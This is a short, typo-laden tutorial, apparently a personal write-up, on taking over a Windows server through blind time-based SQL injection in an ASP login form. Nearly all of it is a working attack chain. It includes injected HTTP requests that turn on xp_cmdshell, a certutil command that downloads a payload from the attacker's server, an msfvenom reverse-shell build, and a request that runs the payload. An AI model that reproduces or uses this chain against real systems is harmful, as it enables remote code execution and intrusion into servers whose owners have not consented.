#  upload your shell by xp_cmdshell  

before Learn Also you can pass any cmd to xp_cmd when is Enable but with Permeations of Corse 
 using my tacnic for return shell using msfvenom with exe formatting 



## i Have Website Exploit with Sql linjection Blind Time Based

<code>GET /loginform.asp?uname='+IF+LEN(DB_NAME())=5+waitfor+delay+'0:0:10'--+-&psw=sks HTTP/1.1</code>


### The Website was Vuln now let's start to execute stored procedure by Burp on Kali Linux 

<code>GET /loginform.asp?uname=';EXEC+sp_configure+'show+advanced+options',+1;--+-&psw=mypassword HTTP/1.0</code>

<code>GET /loginform.asp?uname=';RECONFIGURE;--+-&psw=mypassword HTTP/1.1</code>

<code>GET /loginform.asp?uname=';EXEC+sp_configure+'xp_cmdshell',+1;--+-&psw=mypassword HTTP/1.1</code>

<code>GET /loginform.asp?uname=';RECONFIGURE;--+-&psw=mypassword HTTP/1.1</code>

Using certutil to Test then download file from attacker 

<code>kali@kali:~/msfshell$ python -m SimpleHTTPServer 8089</code>

<code>GET /loginform.asp?uname=';exec+master..xp_cmdshell+'certutil.exe+-urlcache+-split+-f+"http://x.x.x.x:8089"';--+-&psw=mypassword HTTP/1.1</code>

Yes , I Have Get Request from victim <code>x.x.x.x- - [11/Nov/2020 16:48:34] "GET / HTTP/1.1" 200 -</code>

## Create Shell using Msvenom on Kali-linux 

<code>kali@kali:~/msfshell$ msfvenom -p windows/shell_reverse_tcp LHHOST=x.x.x.x LPORT=12345 -f exe > fun.exe </code>


## Download Shell From Attacker 

<code>GET /loginform.asp?uname=';exec+master..xp_cmdshell+'certutil.exe+-urlcache+-split+-f+"http://x.x.x.x:8089/fun.exe"+fun.exe';--+-&psw=mypassword HTTP/1.1</code>

listion For Port Using Netcat on Kali Attacker 

then <code> GET /loginform.asp?uname=';exec+master..xp_cmdshell+'fun.exe';--+-&psw=mypassword HTTP/1.1 </code>

Finaly 
[[https://ibb.co/4ZJJycK]]

Ref.
https://gracefulsecurity.com/sql-injection-exploitation/
https://www.hackingarticles.in/get-reverse-shell-via-windows-one-liner/

